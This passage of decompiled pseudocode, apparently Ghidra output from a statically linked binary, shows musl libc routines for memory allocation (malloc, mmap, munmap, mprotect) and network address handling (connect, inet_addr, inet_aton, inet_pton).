    uVar22 = (ulong)(-(int)param_2 - 0x14U & 0xfff) + 0x14 + param_2;
    if (uVar22 < uVar20 + 0x10) {
      uVar8 = 1;
      uVar16 = uVar22;
    }
    else if ((0x3fff < uVar22) && (uVar13 < (ulong)(long)(int)(uVar8 * 2))) {
      uVar8 = 1;
      uVar16 = uVar22;
    }
  }
  puVar14 = (undefined8 *)mmap((void *)0x0,uVar16,3,0x22,-1,0);
  if (puVar14 != (undefined8 *)0xffffffffffffffff) {
    iVar24 = uVar8 - 1;
    auVar7._8_8_ = 0;
    auVar7._0_8_ = uVar20;
    *(ulong *)pauVar12[2] =
         uVar16 & 0xfffffffffffff000 | (ulong)((uint)*(undefined8 *)pauVar12[2] & 0xfff);
    DAT_001185ac = DAT_001185ac + 1;
    iVar9 = SUB164((ZEXT816(0) << 0x40 | ZEXT816(0xff0)) / auVar7,0) + -1;
    if ((int)uVar8 <= iVar9) {
      iVar9 = iVar24;
    }
    lVar19 = (long)(int)uVar8;
    iVar11 = 0;
    if (-1 < iVar9) {
      iVar11 = iVar9;
    }
LAB_00105de0:
    *(long *)(&DAT_00118770 + uVar25 * 8) = *(long *)(&DAT_00118770 + uVar25 * 8) + lVar19;
    *(undefined8 **)pauVar12[1] = puVar14;
    *(int *)(pauVar12[1] + 8) = (2 << ((byte)iVar11 & 0x1f)) + -1;
    *(int *)(pauVar12[1] + 0xc) = ((2 << ((byte)iVar24 & 0x1f)) - *(int *)(pauVar12[1] + 8)) + -1;
    *puVar14 = pauVar12;
    *(byte *)(*(long *)pauVar12[1] + 8) =
         (byte)iVar11 & 0x1f | *(byte *)(*(long *)pauVar12[1] + 8) & 0xe0;
    iVar24 = *(int *)(pauVar12[1] + 8);
    *(ushort *)pauVar12[2] =
         (short)uVar8 - 1U & 0x1f | 0x20 | (ushort)((param_1 & 0x3f) << 6) |
         *(ushort *)pauVar12[2] & 0xf000;
    *(int *)(pauVar12[1] + 8) = iVar24 + -1;
    if (*(long *)(*pauVar12 + 8) != 0) {
      do {
                    /* WARNING: Do nothing block with infinite loop */
      } while( true );
    }
    if (*(long *)*pauVar12 == 0) {
      plVar3 = (long *)(&__malloc_context)[uVar25 + 10];
      if (plVar3 == (long *)0x0) {
        *(undefined1 (**) [16])*pauVar12 = pauVar12;
        *(undefined1 (**) [16])(*pauVar12 + 8) = pauVar12;
        (&__malloc_context)[uVar25 + 10] = pauVar12;
      }
      else {
        *(long **)(*pauVar12 + 8) = plVar3;
        lVar19 = *plVar3;
        *(long *)*pauVar12 = lVar19;
        *(undefined1 (**) [16])(lVar19 + 8) = pauVar12;
        **(undefined8 **)(*pauVar12 + 8) = pauVar12;
      }
      return 0;
    }
    do {
                    /* WARNING: Do nothing block with infinite loop */
    } while( true );
  }
  *(undefined8 *)pauVar12[2] = 0;
  *pauVar12 = (undefined1  [16])0x0;
  pauVar12[1] = (undefined1  [16])0x0;
  if (DAT_001185b0 == (undefined1 (*) [16])0x0) {
    *(undefined1 (**) [16])*pauVar12 = pauVar12;
    *(undefined1 (**) [16])(*pauVar12 + 8) = pauVar12;
    DAT_001185b0 = pauVar12;
    return -1;
  }
LAB_00106343:
  plVar3 = (long *)DAT_001185b0;
  *(undefined1 (**) [16])(*pauVar12 + 8) = DAT_001185b0;
  lVar19 = *plVar3;
  *(long *)*pauVar12 = lVar19;
  *(undefined1 (**) [16])(lVar19 + 8) = pauVar12;
  **(undefined8 **)(*pauVar12 + 8) = pauVar12;
  return -1;
}


// ---------------------------------------------------------
// Function: __libc_malloc_impl @ 00106530
// ---------------------------------------------------------

/* WARNING: Globals starting with '_' overlap smaller symbols at the same address */

long __libc_malloc_impl(ulong param_1)

{
  byte bVar1;
  uint uVar2;
  ulong uVar3;
  long *__addr;
  long lVar4;
  int *piVar5;
  char cVar6;
  uint uVar7;
  uint uVar8;
  int iVar9;
  long lVar10;
  ulong uVar11;
  ulong uVar12;
  byte bVar13;
  long lVar14;
  bool bVar15;
  
  if (0x7fffffffffffeffe < param_1) {
    piVar5 = __errno_location();
    *piVar5 = 0xc;
    return 0;
  }
  if (param_1 < 0x1ffec) {
    uVar3 = param_1 + 3 >> 4;
    uVar11 = (ulong)(int)uVar3;
    uVar12 = uVar11;
    if (0x9f < param_1 + 3) {
      uVar3 = uVar3 + 1;
      uVar2 = (uint)(uVar3 >> 2) & 0x3fffffff | (uint)(uVar3 >> 1) & 0x7fffffff;
      uVar2 = uVar2 | uVar2 >> 2;
      uVar2 = uVar2 | uVar2 >> 4;
      uVar2 = uVar2 | uVar2 >> 8;
      iVar9 = (char)debruijn32_0[(~uVar2 & uVar2 + 1) * 0x76be629 >> 0x1b] * 4;
      uVar2 = iVar9 - 4;
      if (*(ushort *)(__malloc_size_classes + (long)(iVar9 + -3) * 2) < uVar3) {
        uVar2 = iVar9 - 2;
      }
      uVar7 = uVar2;
      if (*(ushort *)(__malloc_size_classes + (long)(int)uVar2 * 2) < uVar3) {
        uVar7 = uVar2 + 1;
      }
      uVar11 = (ulong)uVar7;
      uVar12 = (long)(int)uVar2;
      if (*(ushort *)(__malloc_size_classes + (long)(int)uVar2 * 2) < uVar3) {
        uVar12 = (long)(int)uVar7;
      }
    }
    if (DAT_00118503 != '\0') {
      __lock(&__malloc_lock);
    }
    uVar2 = DAT_001185ac;
    lVar4 = *(long *)(&DAT_001185f0 + uVar12 * 8);
    if (lVar4 == 0) {
      uVar7 = (uint)uVar11;
      if ((((3 < (int)uVar7) && ((int)uVar7 < 0x20)) && (uVar7 != 6)) &&
         (((uVar11 & 1) == 0 && (*(long *)(&DAT_00118770 + uVar12 * 8) == 0)))) {
        uVar7 = uVar7 | 1;
        lVar4 = *(long *)(&DAT_001185f0 + (long)(int)uVar7 * 8);
        uVar3 = *(ulong *)(&DAT_00118770 + (long)(int)uVar7 * 8);
        if (lVar4 == 0) {
          uVar11 = uVar11 & 0xffffffff;
          if (uVar3 + 3 < 0xd) {
            uVar11 = (ulong)uVar7;
          }
        }
        else {
          if ((*(int *)(lVar4 + 0x18) == 0) && (*(int *)(lVar4 + 0x1c) == 0)) {
            uVar3 = uVar3 + 3;
          }
          if (uVar3 < 0xd) {
            uVar11 = (ulong)uVar7;
            goto LAB_001066a0;
          }
        }
      }
    }
    else {
LAB_001066a0:
      uVar7 = *(uint *)(lVar4 + 0x18);
      uVar8 = -uVar7 & uVar7;
      if (uVar8 != 0) {
        *(uint *)(lVar4 + 0x18) = uVar7 - uVar8;
        bVar13 = debruijn32_0[(-uVar8 & uVar8) * 0x76be629 >> 0x1b];
        lVar14 = (long)(char)bVar13;
        __unlock(&__malloc_lock);
        bVar1 = *(byte *)(lVar4 + 0x20);
        goto joined_r0x00106905;
      }
    }
    iVar9 = alloc_slot(uVar11 & 0xffffffff,param_1);
    if (iVar9 < 0) {
      __unlock(&__malloc_lock);
      return 0;
    }
    lVar4 = *(long *)(&DAT_001185f0 + (long)(int)uVar11 * 8);
    lVar14 = (long)iVar9;
  }
  else {
    __addr = (long *)mmap((void *)0x0,param_1 + 0x14,3,0x22,-1,0);
    if (__addr == (long *)0xffffffffffffffff) {
      return 0;
    }
    if (DAT_00118503 != '\0') {
      __lock(&__malloc_lock);
    }
    bVar15 = DAT_00118930 == -1;
    DAT_00118930 = DAT_00118930 + '\x01';
    if (bVar15) {
      DAT_00118930 = '\x01';
      _DAT_001188f0 = (undefined1  [16])0x0;
      _DAT_00118900 = (undefined1  [16])0x0;
    }
    lVar4 = __malloc_alloc_meta();
    if (lVar4 == 0) {
      __unlock(&__malloc_lock);
      munmap(__addr,param_1 + 0x14);
      return 0;
    }
    *(long **)(lVar4 + 0x10) = __addr;
    iVar9 = 0;
    lVar14 = 0;
    *__addr = lVar4;
    *(undefined4 *)(lVar4 + 0x1c) = 0;
    *(undefined4 *)(lVar4 + 0x18) = 0;
    *(ulong *)(lVar4 + 0x20) = param_1 + 0x1013 & 0xfffffffffffff000 | 0xfe0;
    DAT_001185ac = DAT_001185ac + 1;
  }
  uVar2 = DAT_001185ac;
  bVar13 = (byte)iVar9;
  __unlock(&__malloc_lock);
  bVar1 = *(byte *)(lVar4 + 0x20);
joined_r0x00106905:
  if (((bVar1 & 0x1f) == 0) && (0xfff < *(ulong *)(lVar4 + 0x20))) {
    lVar10 = (*(ulong *)(lVar4 + 0x20) & 0xfffffffffffff000) - 0x10;
  }
  else {
    lVar10 = (long)(int)((uint)*(ushort *)
                                (__malloc_size_classes +
                                (ulong)(*(ushort *)(lVar4 + 0x20) >> 6 & 0x3f) * 2) << 4);
  }
  uVar3 = (lVar10 - param_1) - 4;
  lVar14 = *(long *)(lVar4 + 0x10) + 0x10 + lVar14 * lVar10;
  uVar12 = uVar3 >> 4;
  lVar10 = lVar14 + -4 + lVar10;
  uVar2 = uVar2 & 0xff;
  if (*(char *)(lVar14 + -3) != '\0') {
    uVar2 = (uint)(byte)((char)*(undefined2 *)(lVar14 + -2) + 1);
  }
  if (*(char *)(lVar14 + -4) != '\0') {
    do {
                    /* WARNING: Do nothing block with infinite loop */
    } while( true );
  }
  if (((uVar12 < (ulong)(long)(int)uVar2) &&
      (uVar3 = uVar3 >> 5 | uVar12, uVar3 = uVar3 | uVar3 >> 2,
      uVar2 = uVar2 & ((uint)uVar3 | (uint)(uVar3 >> 4)), uVar12 < (ulong)(long)(int)uVar2)) &&
     (uVar2 = (uVar2 - (int)uVar12) - 1, uVar12 < (ulong)(long)(int)uVar2)) {
    do {
                    /* WARNING: Do nothing block with infinite loop */
    } while( true );
  }
  if (uVar2 != 0) {
    *(short *)(lVar14 + -2) = (short)uVar2;
    *(undefined1 *)(lVar14 + -3) = 0xe0;
    lVar14 = lVar14 + (int)(uVar2 << 4);
    *(undefined1 *)(lVar14 + -4) = 0;
  }
  lVar4 = *(long *)(lVar4 + 0x10);
  cVar6 = '\0';
  *(byte *)(lVar14 + -3) = bVar13;
  *(short *)(lVar14 + -2) = (short)((lVar14 - lVar4) - 0x10U >> 4);
  iVar9 = ((int)lVar10 - (int)lVar14) - (int)param_1;
  if (iVar9 != 0) {
    *(undefined1 *)(lVar10 + -iVar9) = 0;
    if (iVar9 < 5) {
      *(byte *)(lVar14 + -3) = (*(byte *)(lVar14 + -3) & 0x1f) + (char)iVar9 * ' ';
      return lVar14;
    }
    *(int *)(lVar10 + -4) = iVar9;
    cVar6 = -0x60;
    *(undefined1 *)(lVar10 + -5) = 0;
    bVar13 = *(byte *)(lVar14 + -3);
  }
  *(byte *)(lVar14 + -3) = (bVar13 & 0x1f) + cVar6;
  return lVar14;
}


// ---------------------------------------------------------
// Function: __malloc_allzerop @ 001069f0
// ---------------------------------------------------------

bool __malloc_allzerop(ulong param_1)

{
  ulong uVar1;
  uint uVar2;
  int iVar3;
  ulong uVar4;
  long lVar5;
  uint uVar6;
  bool bVar7;
  
  if ((param_1 & 0xf) != 0) {
    do {
                    /* WARNING: Do nothing block with infinite loop */
    } while( true );
  }
  uVar4 = (ulong)*(ushort *)(param_1 - 2);
  uVar2 = *(byte *)(param_1 - 3) & 0x1f;
  uVar6 = *(byte *)(param_1 - 3) & 0x1f;
  if (*(char *)(param_1 - 4) != '\0') {
    if (*(ushort *)(param_1 - 2) != 0) {
      do {
                    /* WARNING: Do nothing block with infinite loop */
      } while( true );
    }
    uVar4 = (ulong)*(int *)(param_1 - 8);
    if (*(int *)(param_1 - 8) < 0x10000) {
      do {
                    /* WARNING: Do nothing block with infinite loop */
      } while( true );
    }
  }
  iVar3 = (int)uVar4;
  lVar5 = param_1 - (long)(iVar3 << 4);
  uVar1 = *(ulong *)(lVar5 + -0x10);
  if (lVar5 + -0x10 != *(long *)(uVar1 + 0x10)) {
    do {
                    /* WARNING: Do nothing block with infinite loop */
    } while( true );
  }
  if ((*(byte *)(uVar1 + 0x20) & 0x1f) < uVar2) {
    do {
                    /* WARNING: Do nothing block with infinite loop */
    } while( true );
  }
  if ((*(uint *)(uVar1 + 0x18) >> uVar6 & 1) != 0) {
    do {
                    /* WARNING: Do nothing block with infinite loop */
    } while( true );
  }
  if ((*(uint *)(uVar1 + 0x1c) >> uVar6 & 1) != 0) {
    do {
                    /* WARNING: Do nothing block with infinite loop */
    } while( true );
  }
  if (*(long *)(uVar1 & 0xfffffffffffff000) != __malloc_context) {
    do {
                    /* WARNING: Do nothing block with infinite loop */
    } while( true );
  }
  uVar6 = *(ushort *)(uVar1 + 0x20) >> 6 & 0x3f;
  if ((byte)uVar6 < 0x30) {
    if (iVar3 < (int)(uVar2 * *(ushort *)(__malloc_size_classes + (ulong)uVar6 * 2))) {
      do {
                    /* WARNING: Do nothing block with infinite loop */
      } while( true );
    }
    if ((int)((uVar2 + 1) * (uint)*(ushort *)(__malloc_size_classes + (ulong)uVar6 * 2)) <= iVar3) {
LAB_00106abe:
      do {
                    /* WARNING: Do nothing block with infinite loop */
      } while( true );
    }
    if (*(ulong *)(uVar1 + 0x20) < 0x1000) goto LAB_00106ac9;
  }
  else {
    if ((~*(ushort *)(uVar1 + 0x20) & 0xfc0) != 0) goto LAB_00106abe;
    if (*(ulong *)(uVar1 + 0x20) < 0x1000) {
      return true;
    }
  }
  if (((*(ulong *)(uVar1 + 0x20) & 0xfffffffffffff000) >> 4) - 1 < uVar4) {
    do {
                    /* WARNING: Do nothing block with infinite loop */
    } while( true );
  }
LAB_00106ac9:
  uVar2 = *(ushort *)(uVar1 + 0x20) >> 6 & 0x3f;
  if (0x2f < (byte)uVar2) {
    return true;
  }
  bVar7 = false;
  if (((*(byte *)(uVar1 + 0x20) & 0x1f) == 0) && (0xfff < *(ulong *)(uVar1 + 0x20))) {
    bVar7 = (*(ulong *)(uVar1 + 0x20) & 0xfffffffffffff000) - 0x10 <
            (ulong)(long)(int)((uint)*(ushort *)(__malloc_size_classes + (ulong)uVar2 * 2) << 4);
  }
  return bVar7;
}


// ---------------------------------------------------------
// Function: uname @ 00106b90
// ---------------------------------------------------------

int uname(utsname *__name)

{
  int iVar1;
  
  syscall();
  iVar1 = __syscall_ret(0x3f);
  return iVar1;
}


// ---------------------------------------------------------
// Function: dummy @ 00106bb0
// ---------------------------------------------------------

void dummy(void)

{
  return;
}


// ---------------------------------------------------------
// Function: mmap @ 00106bc0
// ---------------------------------------------------------

/* WARNING: Removing unreachable block (ram,0x00106bfa) */
/* WARNING: Removing unreachable block (ram,0x00106bff) */
/* WARNING: Removing unreachable block (ram,0x00106c0c) */

void * mmap(void *__addr,size_t __len,int __prot,int __flags,int __fd,__off_t __offset)

{
  void *pvVar1;
  int *piVar2;
  
  if ((__offset & 0xfffU) != 0) {
    piVar2 = __errno_location();
    *piVar2 = 0x16;
    return (void *)0xffffffffffffffff;
  }
  if (0x7ffffffffffffffe < __len) {
    piVar2 = __errno_location();
    *piVar2 = 0xc;
    return (void *)0xffffffffffffffff;
  }
  if ((__flags & 0x10U) != 0) {
    __vm_wait();
  }
  syscall();
  pvVar1 = (void *)__syscall_ret(9,__len,(long)__prot);
  return pvVar1;
}


// ---------------------------------------------------------
// Function: mprotect @ 00106ca0
// ---------------------------------------------------------

int mprotect(void *__addr,size_t __len,int __prot)

{
  int iVar1;
  
  syscall();
  iVar1 = __syscall_ret(10,((long)__addr + __len + 0xfff & 0xfffffffffffff000) -
                           ((ulong)__addr & 0xfffffffffffff000),(long)__prot);
  return iVar1;
}


// ---------------------------------------------------------
// Function: dummy @ 00106ce0
// ---------------------------------------------------------

void dummy(void)

{
  return;
}


// ---------------------------------------------------------
// Function: munmap @ 00106cf0
// ---------------------------------------------------------

int munmap(void *__addr,size_t __len)

{
  int iVar1;
  
  __vm_wait();
  syscall();
  iVar1 = __syscall_ret(0xb,__len);
  return iVar1;
}


// ---------------------------------------------------------
// Function: connect @ 00106d20
// ---------------------------------------------------------

int connect(int __fd,sockaddr *__addr,socklen_t __len)

{
  undefined8 uVar1;
  int iVar2;
  
  uVar1 = __syscall_cp(0x2a,(long)__fd,__addr,__len,0,0,0);
  iVar2 = __syscall_ret(uVar1);
  return iVar2;
}


// ---------------------------------------------------------
// Function: htons @ 00106d50
// ---------------------------------------------------------

uint16_t htons(uint16_t __hostshort)

{
  return __hostshort << 8 | __hostshort >> 8;
}


// ---------------------------------------------------------
// Function: inet_addr @ 00106d60
// ---------------------------------------------------------

in_addr_t inet_addr(char *__cp)

{
  int iVar1;
  in_addr iVar2;
  long in_FS_OFFSET;
  in_addr local_14;
  long local_10;
  
  local_10 = *(long *)(in_FS_OFFSET + 0x28);
  iVar1 = inet_aton(__cp,&local_14);
  iVar2.s_addr = 0xffffffff;
  if (iVar1 != 0) {
    iVar2.s_addr = local_14.s_addr;
  }
  if (local_10 == *(long *)(in_FS_OFFSET + 0x28)) {
    return iVar2.s_addr;
  }
                    /* WARNING: Subroutine does not return */
  __stack_chk_fail();
}


// ---------------------------------------------------------
// Function: inet_aton @ 00106db0
// ---------------------------------------------------------

int inet_aton(char *__cp,in_addr *__inp)

{
  char cVar1;
  ulong uVar2;
  int iVar3;
  long lVar4;
  long in_FS_OFFSET;
  char *local_108;
  undefined1 local_100 [16];
  undefined1 local_f0 [16];
  long local_88;
  
  lVar4 = 0;
  local_88 = *(long *)(in_FS_OFFSET + 0x28);
  local_100 = (undefined1  [16])0x0;
  local_f0 = (undefined1  [16])0x0;
  do {
    uVar2 = strtoul(__cp,&local_108,0);
    *(ulong *)(local_100 + lVar4 * 8) = uVar2;
    if ((local_108 == __cp) ||
       (((cVar1 = *local_108, cVar1 != '\0' && (cVar1 != '.')) || (9 < (int)*__cp - 0x30U)))) break;
    if (cVar1 == '\0') {
      iVar3 = (int)lVar4;
      if (iVar3 == 1) {
LAB_00106ecd:
        local_f0._0_8_ = local_100._8_8_ & 0xffff;
        local_100._8_8_ = (ulong)local_100._8_8_ >> 0x10;
LAB_00106edc:
        local_f0._8_8_ = local_f0._0_8_ & 0xff;
        local_f0._0_8_ = (ulong)local_f0._0_8_ >> 8;
      }
      else {
        if (iVar3 == 2) goto LAB_00106edc;
        if (iVar3 == 0) {
          local_100._8_8_ = ZEXT48(local_100._0_4_ & 0xffffff);
          local_100._0_8_ = (ulong)local_100._0_8_ >> 0x18;
          goto LAB_00106ecd;
        }
      }
      lVar4 = 0;
      goto LAB_00106e8b;
    }
    lVar4 = lVar4 + 1;
    __cp = local_108 + 1;
  } while (lVar4 != 4);
LAB_00106e44:
  iVar3 = 0;
  goto LAB_00106e46;
  while( true ) {
    *(char *)((long)&__inp->s_addr + lVar4) = (char)*(ulong *)(local_100 + lVar4 * 8);
    lVar4 = lVar4 + 1;
    if (lVar4 == 4) break;
LAB_00106e8b:
    if (0xff < *(ulong *)(local_100 + lVar4 * 8)) goto LAB_00106e44;
  }
  iVar3 = 1;
LAB_00106e46:
  if (local_88 != *(long *)(in_FS_OFFSET + 0x28)) {
                    /* WARNING: Subroutine does not return */
    __stack_chk_fail();
  }
  return iVar3;
}


// ---------------------------------------------------------
// Function: inet_pton @ 00106f20
// ---------------------------------------------------------

int inet_pton(int __af,char *__cp,void *__buf)

{
  ushort *__src;
  char cVar1;
  char cVar2;
  char cVar5;
  uint uVar13;
  long lVar14;
  int *piVar15;
  int iVar16;
  char *pcVar17;
  int iVar18;
  long lVar19;
  uint uVar20;
  uint uVar21;
  long in_FS_OFFSET;
  bool bVar22;
  ushort uVar23;
  undefined2 uVar24;
  ushort uVar36;
  ushort uVar37;
  ushort uVar38;
  undefined1 auVar27 [12];
  undefined1 auVar29 [16];
  undefined1 auVar39 [16];
  ushort uVar50;
  ushort uVar51;
  ushort uVar52;
  ushort uVar53;
  ushort uVar54;
  ushort uVar55;
  ushort uVar56;
  ushort uVar57;
  ushort local_28 [4];
  ushort local_20;
  ushort uStack_1e;
  ushort uStack_1c;
  ushort auStack_1a [5];
  long local_10;
  char cVar3;
  char cVar4;
  char cVar6;
  char cVar7;
  char cVar8;
  char cVar9;
  char cVar10;
  char cVar11;
  byte bVar12;
  undefined3 uVar25;
  undefined4 uVar26;
  undefined1 auVar30 [16];
  undefined1 auVar31 [16];
  undefined1 auVar32 [16];
  undefined1 auVar28 [16];
  undefined1 auVar33 [16];
  undefined1 auVar34 [16];
  undefined1 auVar35 [16];
  undefined1 auVar40 [16];
  undefined1 auVar41 [16];
  undefined1 auVar42 [16];
  undefined1 auVar43 [16];
  undefined1 auVar44 [16];
  undefined1 auVar45 [16];
  undefined1 auVar46 [16];
  undefined1 auVar47 [16];
  undefined1 auVar48 [16];
  undefined1 auVar49 [16];
  
  local_10 = *(long *)(in_FS_OFFSET + 0x28);
  if (__af == 2) {
    lVar19 = 0;
    do {
      lVar14 = 0;
      iVar16 = 0;
      do {
        pcVar17 = __cp + lVar14;
        if (9 < (int)*pcVar17 - 0x30U) {
          iVar18 = (int)lVar14;
          if (iVar18 == 0) goto LAB_00107001;
          if (iVar18 == 1) goto LAB_00107092;
          iVar18 = 2;
          goto LAB_00107089;
        }
        lVar14 = lVar14 + 1;
        iVar16 = *pcVar17 + -0x30 + iVar16 * 10;
      } while (lVar14 != 3);
      iVar18 = 3;
LAB_00107089:
      if (*__cp == '0') break;
LAB_00107092:
      if (0xff < iVar16) break;
      *(char *)((long)__buf + lVar19) = (char)iVar16;
      if (__cp[iVar18] == '\0') {
        uVar20 = (uint)((int)lVar19 == 3);
        goto LAB_00107003;
      }
      if (__cp[iVar18] != '.') break;
      lVar19 = lVar19 + 1;
      __cp = __cp + (long)iVar18 + 1;
    } while (lVar19 != 4);
  }
  else {
    if (__af != 10) {
      piVar15 = __errno_location();
      *piVar15 = 0x61;
      uVar20 = 0xffffffff;
      goto LAB_00107003;
    }
    cVar1 = *__cp;
    if (cVar1 != ':') {
LAB_00106f57:
      uVar21 = 0xffffffff;
      uVar20 = 0;
      do {
        bVar22 = uVar21 == 0xffffffff;
        pcVar17 = __cp;
        if ((cVar1 == ':') && (bVar22)) {
          local_28[uVar20 & 7] = 0;
          pcVar17 = __cp + 1;
          uVar21 = uVar20;
          if (__cp[1] == '\0') {
            bVar22 = false;
            goto LAB_001071cc;
          }
          if (uVar20 == 7) goto LAB_00107001;
          uVar20 = uVar20 + 1;
          bVar22 = false;
        }
        lVar19 = 0;
        iVar16 = 0;
        do {
          uVar23 = (ushort)iVar16;
          uVar13 = (int)pcVar17[lVar19] - 0x30;
          if (9 < uVar13) {
            iVar18 = (int)(char)(pcVar17[lVar19] | 0x20);
            if (5 < iVar18 - 0x61U) {
              lVar14 = (long)(int)lVar19;
              if ((int)lVar19 == 0) goto LAB_00107001;
              goto LAB_00106fda;
            }
            uVar13 = iVar18 - 0x57;
          }
          lVar19 = lVar19 + 1;
          iVar16 = iVar16 * 0x10 + uVar13;
          uVar23 = (ushort)iVar16;
        } while (lVar19 != 4);
        lVar14 = 4;
LAB_00106fda:
        local_28[uVar20 & 7] = uVar23;
        cVar1 = pcVar17[lVar14];
        if (cVar1 == '\0') {
          if ((uVar21 == 0xffffffff) && (uVar20 != 7)) goto LAB_00107001;
          bVar22 = false;
          goto LAB_00107128;
        }
        if (uVar20 == 7) goto LAB_00107001;
        if (cVar1 != ':') goto LAB_0010727c;
        __cp = pcVar17 + lVar14 + 1;
        uVar20 = uVar20 + 1;
        cVar1 = *__cp;
      } while( true );
    }
    if (__cp[1] == ':') {
      __cp = __cp + 1;
      cVar1 = ':';
      goto LAB_00106f57;
    }
  }
  goto LAB_00107001;
LAB_0010727c:
  if ((cVar1 == '.') && ((5 < (int)uVar20 || (!bVar22)))) {
    uVar20 = uVar20 + 1;
    bVar22 = true;
    local_28[uVar20 & 7] = 0;
LAB_00107128:
    if (uVar21 != 0xffffffff) {
LAB_001071cc:
      __src = local_28 + (int)uVar21;
      memmove(auStack_1a + ((long)(int)uVar21 - (long)(int)uVar20),__src,
              (long)(int)((uVar20 - uVar21) * 2 + 2));
      if ((int)uVar20 < 7) {
        lVar19 = 1;
        iVar16 = -uVar20 + 7;
        *__src = 0;
        if (1 < iVar16) {
          if ((-uVar20 + 6 & 1) != 0) {
            local_28[(long)(int)uVar21 + 1] = 0;
            lVar19 = 2;
            if (iVar16 < 3) goto LAB_00107135;
          }
          do {
            __src[lVar19] = 0;
            local_28[(long)(int)uVar21 + lVar19 + 1] = 0;
            lVar19 = lVar19 + 2;
          } while ((int)lVar19 < iVar16);
        }
      }
    }
LAB_00107135:
    uVar20 = 1;
    uVar50 = (ushort)DAT_001154a8 & local_28[0];
    uVar51 = DAT_001154a8._2_2_ & local_28[1];
    uVar52 = DAT_001154a8._4_2_ & local_28[2];
    uVar53 = DAT_001154a8._6_2_ & local_28[3];
    uVar54 = (ushort)DAT_001154a8 & local_20;
    uVar55 = DAT_001154a8._2_2_ & uStack_1e;
    uVar56 = DAT_001154a8._4_2_ & uStack_1c;
    uVar57 = DAT_001154a8._6_2_ & auStack_1a[0];
    uVar23 = local_28[0] >> 8 & (ushort)DAT_001154a8;
    uVar36 = local_28[1] >> 8 & DAT_001154a8._2_2_;
    uVar37 = local_28[2] >> 8 & DAT_001154a8._4_2_;
    uVar38 = local_28[3] >> 8 & DAT_001154a8._6_2_;
    cVar1 = (0 < (short)uVar54) * ((short)uVar54 < 0x100) * (char)uVar54 - (0xff < (short)uVar54);
    cVar2 = (0 < (short)uVar55) * ((short)uVar55 < 0x100) * (char)uVar55 - (0xff < (short)uVar55);
    cVar3 = (0 < (short)uVar56) * ((short)uVar56 < 0x100) * (char)uVar56 - (0xff < (short)uVar56);
    cVar4 = (0 < (short)uVar57) * ((short)uVar57 < 0x100) * (char)uVar57 - (0xff < (short)uVar57);
    uVar54 = (ushort)DAT_001154a8 & local_20 >> 8;
    uVar55 = DAT_001154a8._2_2_ & uStack_1e >> 8;
    uVar56 = DAT_001154a8._4_2_ & uStack_1c >> 8;
    uVar57 = DAT_001154a8._6_2_ & auStack_1a[0] >> 8;
    cVar5 = (uVar23 != 0) * (uVar23 < 0x100) * (char)uVar23 - (0xff < uVar23);
    cVar6 = (uVar36 != 0) * (uVar36 < 0x100) * (char)uVar36 - (0xff < uVar36);
    uVar24 = CONCAT11(cVar6,cVar5);
    cVar7 = (uVar37 != 0) * (uVar37 < 0x100) * (char)uVar37 - (0xff < uVar37);
    uVar25 = CONCAT12(cVar7,uVar24);
    cVar8 = (uVar38 != 0) * (uVar38 < 0x100) * (char)uVar38 - (0xff < uVar38);
    uVar26 = CONCAT13(cVar8,uVar25);
    cVar9 = (uVar54 != 0) * (uVar54 < 0x100) * (char)uVar54 - (0xff < uVar54);
    cVar10 = (uVar55 != 0) * (uVar55 < 0x100) * (char)uVar55 - (0xff < uVar55);
    cVar11 = (uVar56 != 0) * (uVar56 < 0x100) * (char)uVar56 - (0xff < uVar56);
    bVar12 = (uVar57 != 0) * (uVar57 < 0x100) * (char)uVar57 - (0xff < uVar57);
    auVar27._0_8_ = CONCAT44((uint)bVar12 << 0x18,uVar26);
    auVar27._8_4_ = uVar26;
    auVar28._12_4_ = uVar26;
    auVar28._0_12_ = auVar27;
    auVar35._0_14_ = auVar28._0_14_;
    auVar35[0xe] = bVar12;
    auVar35[0xf] = cVar4;
    auVar34._14_2_ = auVar35._14_2_;
    auVar34._0_13_ = auVar28._0_13_;
    auVar34[0xd] = cVar3;
    auVar33._13_3_ = auVar34._13_3_;
    auVar33[0xc] = cVar11;
    auVar33._0_12_ = auVar27;
    auVar32._12_4_ = auVar33._12_4_;
    auVar32._0_11_ = auVar27._0_11_;
    auVar32[0xb] = cVar2;
    auVar31._11_5_ = auVar32._11_5_;
    auVar31._0_10_ = auVar27._0_10_;
    auVar31[10] = cVar10;
    auVar30._10_6_ = auVar31._10_6_;
    auVar30._0_9_ = auVar27._0_9_;
    auVar30[9] = cVar1;
    auVar29._9_7_ = auVar30._9_7_;
    auVar29[8] = cVar9;
    auVar29._0_8_ = auVar27._0_8_;
    auVar49[0xe] = bVar12;
    auVar49._0_14_ = auVar35._0_14_;
    auVar49[0xf] = cVar4;
    auVar48._14_2_ = auVar49._14_2_;
    auVar48[0xd] = cVar3;
    auVar48._0_13_ = auVar34._0_13_;
    auVar47._13_3_ = auVar48._13_3_;
    auVar47[0xc] = cVar11;
    auVar47._0_12_ = auVar27;
    auVar46._12_4_ = auVar47._12_4_;
    auVar46[0xb] = cVar2;
    auVar46._0_11_ = auVar32._0_11_;
    auVar45._11_5_ = auVar46._11_5_;
    auVar45[10] = cVar10;
    auVar45._0_10_ = auVar31._0_10_;
    auVar44._10_6_ = auVar45._10_6_;
    auVar44[9] = cVar1;
    auVar44._0_9_ = auVar30._0_9_;
    auVar43._9_7_ = auVar44._9_7_;
    auVar43[8] = cVar9;
    auVar43._0_8_ = auVar27._0_8_;
    auVar42._8_8_ = auVar43._8_8_;
    auVar42[7] = (0 < (short)uVar53) * ((short)uVar53 < 0x100) * (char)uVar53 -
                 (0xff < (short)uVar53);
    auVar42[6] = cVar8;
    auVar42[5] = (0 < (short)uVar52) * ((short)uVar52 < 0x100) * (char)uVar52 -
                 (0xff < (short)uVar52);
    auVar42[4] = cVar7;
    auVar42._0_4_ = uVar26;
    auVar41._4_12_ = auVar42._4_12_;
    auVar41[3] = (0 < (short)uVar51) * ((short)uVar51 < 0x100) * (char)uVar51 -
                 (0xff < (short)uVar51);
    auVar41._0_3_ = uVar25;
    auVar40._3_13_ = auVar41._3_13_;
    auVar40[2] = cVar6;
    auVar40._0_2_ = uVar24;
    auVar39._2_14_ = auVar40._2_14_;
    auVar39[1] = (0 < (short)uVar50) * ((short)uVar50 < 0x100) * (char)uVar50 -
                 (0xff < (short)uVar50);
    auVar39[0] = cVar5;
    *(long *)__buf = auVar39._0_8_;
    *(long *)((long)__buf + 8) = auVar29._8_8_;
    if (bVar22) {
      iVar16 = inet_pton(2,pcVar17,(void *)((long)__buf + 0xc));
      uVar20 = (uint)(iVar16 == 1);
    }
